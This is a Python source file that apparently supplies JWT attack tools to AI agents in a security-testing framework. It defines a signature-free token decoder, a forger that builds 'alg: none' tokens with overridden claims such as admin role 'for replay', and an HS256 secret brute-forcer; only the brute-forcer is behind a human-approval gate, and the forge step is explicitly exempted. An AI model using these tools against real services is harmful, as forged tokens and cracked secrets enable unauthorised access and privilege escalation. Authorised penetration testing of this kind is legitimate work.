"""JSON Web Token helpers used by auth/session agents."""

from __future__ import annotations

import base64
import json
from typing import Any

import jwt as pyjwt
from langchain_core.tools import tool

from ..hitl import require_approval


def _b64url_encode_json(obj: dict) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


@tool("decode_jwt")
def decode_jwt(token: str) -> dict[str, Any]:
    """Decode a JWT without verifying its signature. Returns header + payload."""
    token = token.strip()
    if token.startswith("Bearer "):
        token = token[len("Bearer ") :]
    try:
        hdr = pyjwt.get_unverified_header(token)
    except Exception as e:  # noqa: BLE001
        hdr = {"error": f"header decode failed: {e}"}
    try:
        payload = pyjwt.decode(token, options={"verify_signature": False})
    except Exception as e:  # noqa: BLE001
        payload = {"error": f"payload decode failed: {e}"}
    return {"header": hdr, "payload": payload}


@tool("forge_none_alg")
def forge_none_alg(token: str, payload_overrides: dict[str, Any] | None = None) -> dict[str, Any]:
    """Forge a JWT with ``alg: none`` from an existing token.

    Optionally overrides payload fields (e.g. ``{"role": "admin"}``). Returns
    the forged token string for replay. This is a client-side forge — no HITL
    needed here; the risky part is *submitting* the token, which the http_post
    tool will HITL-gate if appropriate.
    """
    original = decode_jwt.invoke({"token": token})
    header = {"alg": "none", "typ": "JWT"}
    payload = dict(original.get("payload", {}))
    if payload_overrides:
        payload.update(payload_overrides)
    forged = f"{_b64url_encode_json(header)}.{_b64url_encode_json(payload)}."
    return {"original": original, "forged": forged}


@tool("bruteforce_hs256")
def bruteforce_hs256(
    token: str, candidate_secrets: list[str]
) -> dict[str, Any]:
    """Try a list of candidate HS256 secrets against the token.

    HITL-gated because large candidate lists can block the event loop.
    """
    require_approval(
        tool="bruteforce_hs256",
        risk="medium",
        summary=f"HS256 brute-force with {len(candidate_secrets)} candidate secret(s)",
        arguments={"candidate_count": len(candidate_secrets)},
    )
    for secret in candidate_secrets:
        try:
            decoded = pyjwt.decode(token, secret, algorithms=["HS256"])
            return {"cracked": True, "secret": secret, "decoded": decoded}
        except Exception:
            continue
    return {"cracked": False, "tried": len(candidate_secrets)}


JWT_TOOLS = [decode_jwt, forge_none_alg, bruteforce_hs256]
